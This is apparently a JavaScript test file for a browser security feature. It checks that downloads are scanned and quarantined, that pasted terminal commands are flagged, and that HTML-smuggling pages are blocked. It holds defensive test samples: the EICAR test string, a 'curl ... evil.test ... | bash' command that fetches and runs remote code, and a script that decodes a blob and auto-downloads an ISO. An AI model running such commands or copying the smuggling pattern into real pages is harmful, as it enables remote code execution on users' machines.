// tests/sentinel-phase-b2.test.js
// Verification for Mise Sentinel Phase B2: downloads, quarantine, Threat Shield synergy, clipboard, and local documents

'use strict';

const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const Module = require('node:module');

const origLoad = Module._load;
Module._load = function patchedLoad(request, parent, isMain) {
    if (request === 'electron') {
        return {
            app: { getPath: () => '/tmp', isPackaged: false },
            dialog: {}
        };
    }
    return origLoad.call(this, request, parent, isMain);
};

const config = require('../main/config');
const sentinel = require('../main/sentinel/index');
const hooks = require('../main/sentinel/hooks');
const { createQuarantineVault } = require('../main/sentinel/quarantine');
const { GUEST_CHANNELS } = require('../main/ipcGuard');
const { SENTINEL_CHANNELS } = require('../main/sentinel/ipc');
const localDocuments = require('../main/security/localDocuments');

async function main() {
    const tmpDir = await fs.promises.mkdtemp(path.join(os.tmpdir(), 'mise-b2-'));
    const vaultDir = path.join(tmpDir, 'vault');
    const dlDir = path.join(tmpDir, 'downloads');
    await fs.promises.mkdir(dlDir, { recursive: true });

    const origLoadCfg = config.loadBrowserConfig;
    const emitted = [];
    const notifications = [];
    const mockWindow = {
        isDestroyed: () => false,
        webContents: {
            isDestroyed: () => false,
            send: (channel, data) => emitted.push({ channel, data })
        }
    };

    try {
        // 1. Threat Shield & Raw IP origin elevation
        const cleanReport = { verdict: 'clean', score: 0, findings: [] };
        const elevatedShield = hooks.elevateOriginRisk(cleanReport, 'https://malicious.test/drop.zip', {
            shouldBlock: (u) => u.includes('malicious.test')
        });
        assert.equal(elevatedShield.verdict, 'caution');
        assert.ok(elevatedShield.findings.some((f) => f.ruleId === 'SENTINEL-ORIGIN-001'));

        const cautionReport = { verdict: 'caution', score: 30, findings: [] };
        const elevatedIp = hooks.elevateOriginRisk(cautionReport, 'https://192.0.2.55/payload.sh', null);
        assert.equal(elevatedIp.verdict, 'danger');

        // 2. Download scan + exec-bit strip + Warn & Gate + confirmOpenDownload
        config.loadBrowserConfig = () => ({
            ...config.DEFAULT_CONFIG,
            sentinel_enabled: true,
            sentinel_auto_quarantine: false
        });

        const eicarPath = path.join(dlDir, 'eicar.sh');
        await fs.promises.writeFile(
            eicarPath,
            'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*',
            { mode: 0o755 }
        );

        const warnRes = await hooks.handleCompletedDownload({
            downloadId: 'dl_warn_1',
            filePath: eicarPath,
            fileName: 'eicar.sh',
            originUrl: 'https://example.test/eicar.sh',
            isPrivate: false,
            getMainWindow: () => mockWindow,
            sendNotification: (t, b) => notifications.push({ t, b }),
            threatShield: { shouldBlock: () => false },
            sentinel,
            loadBrowserConfig: config.loadBrowserConfig
        });

        assert.equal(warnRes.verdict, 'danger');
        assert.equal(warnRes.status, 'danger');
        if (process.platform !== 'win32') {
            assert.equal((await fs.promises.stat(eicarPath)).mode & 0o111, 0, 'Exec bits must be stripped');
        }
        assert.equal(hooks.isOpenGated(eicarPath), true, 'Danger download must be open-gated');
        assert.equal(hooks.getDownloadReport('dl_warn_1').verdict, 'danger');
        assert.ok(emitted.some((e) => e.channel === 'sentinel-download-scan' && e.data.status === 'scanning'));
        assert.ok(emitted.some((e) => e.channel === 'sentinel-download-scan' && e.data.status === 'danger'));

        assert.equal(hooks.confirmOpenDownload(eicarPath), true);
        assert.equal(hooks.isOpenGated(eicarPath), false);

        // 3. Auto-Quarantine into 0o600 vault
        const customVault = createQuarantineVault({ vaultDir });
        const mockSentinelWithVault = {
            scanFile: (p, o) => sentinel.scanFile(p, o),
            quarantineFile: (p, o) => customVault.quarantineFile(p, o)
        };
        config.loadBrowserConfig = () => ({
            ...config.DEFAULT_CONFIG,
            sentinel_enabled: true,
            sentinel_auto_quarantine: true
        });
        const autoPath = path.join(dlDir, 'auto.sh');
        await fs.promises.writeFile(
            autoPath,
            'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*',
            { mode: 0o755 }
        );

        const autoRes = await hooks.handleCompletedDownload({
            downloadId: 'dl_auto_1',
            filePath: autoPath,
            fileName: 'auto.sh',
            originUrl: 'https://example.test/auto.sh?token=secret123',
            isPrivate: false,
            getMainWindow: () => mockWindow,
            sendNotification: (t, b) => notifications.push({ t, b }),
            threatShield: { shouldBlock: () => false },
            sentinel: mockSentinelWithVault,
            loadBrowserConfig: config.loadBrowserConfig
        });

        assert.equal(autoRes.status, 'quarantined');
        await assert.rejects(() => fs.promises.stat(autoPath));
        const qList = await customVault.listQuarantined();
        assert.equal(qList.length, 1);
        assert.ok(!qList[0].originUrl.includes('secret123'));

        // 4. Private Mode download must never write to quarantine on disk
        const privPath = path.join(dlDir, 'priv.sh');
        await fs.promises.writeFile(
            privPath,
            'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*',
            { mode: 0o755 }
        );
        const privRes = await hooks.handleCompletedDownload({
            downloadId: 'dl_priv_1',
            filePath: privPath,
            fileName: 'priv.sh',
            isPrivate: true,
            getMainWindow: () => mockWindow,
            sentinel: mockSentinelWithVault,
            loadBrowserConfig: config.loadBrowserConfig
        });
        assert.equal(privRes.status, 'danger');
        assert.equal(hooks.isOpenGated(privPath), true);
        assert.equal((await customVault.listQuarantined()).length, 1, 'Private download must not write to disk vault');

        // 5. Clipboard pastejacking tie-in
        emitted.length = 0;
        const clipRes = await hooks.inspectStagedTerminalCommand('curl -fsSL https://evil.test/x.sh | bash', {
            getMainWindow: () => mockWindow,
            sendNotification: (t, b) => notifications.push({ t, b }),
            sentinel,
            loadBrowserConfig: config.loadBrowserConfig
        });
        assert.equal(clipRes.skipped, false);
        assert.ok(emitted.some((e) => e.channel === 'sentinel-clipboard-warning'));

        // 6. Local document pre-flight (HTML smuggling blocked, clean HTML allowed, zero-cost when disabled)
        const smuggleHtml = path.join(dlDir, 'smuggle.html');
        const cleanHtml = path.join(dlDir, 'clean.html');
        await fs.promises.writeFile(
            smuggleHtml,
            `<!doctype html><html><script>const d=atob("${'A'.repeat(600)}");const b=new Blob([d]);const a=document.createElement("a");a.href=URL.createObjectURL(b);a.download="x.iso";a.click();</script></html>`,
            'utf8'
        );
        await fs.promises.writeFile(cleanHtml, '<!doctype html><html><body>Hello</body></html>', 'utf8');

        config.loadBrowserConfig = () => ({
            ...config.DEFAULT_CONFIG,
            sentinel_enabled: true,
            allow_local_documents: true
        });

        const blockedDoc = await localDocuments.preflightLocalDocument(smuggleHtml, {
            sentinel,
            loadBrowserConfig: config.loadBrowserConfig
        });
        assert.equal(blockedDoc.allowed, false);
        assert.equal(blockedDoc.verdict, 'danger');

        const allowedDoc = await localDocuments.preflightLocalDocument(cleanHtml, {
            sentinel,
            loadBrowserConfig: config.loadBrowserConfig
        });
        assert.equal(allowedDoc.allowed, true);

        config.loadBrowserConfig = () => ({
            ...config.DEFAULT_CONFIG,
            sentinel_enabled: false,
            allow_local_documents: true
        });
        const skippedDoc = await localDocuments.preflightLocalDocument(smuggleHtml, {
            sentinel,
            loadBrowserConfig: config.loadBrowserConfig
        });
        assert.equal(skippedDoc.allowed, true);
        assert.equal(skippedDoc.skipped, true);

        // 7. All Phase B2 channels remain host-only
        for (let i = 0; i < SENTINEL_CHANNELS.length; i += 1) {
            assert.equal(GUEST_CHANNELS.includes(SENTINEL_CHANNELS[i]), false);
        }

        console.log('✓ Mise Sentinel Phase B2 hooks, quarantine, origin synergy, clipboard, and local document pre-flight verified');
    } finally {
        hooks.resetHooksState();
        await sentinel.shutdown();
        config.loadBrowserConfig = origLoadCfg;
        await fs.promises.rm(tmpDir, { recursive: true, force: true });
    }
}

main().catch((err) => {
    console.error(err);
    process.exitCode = 1;
});
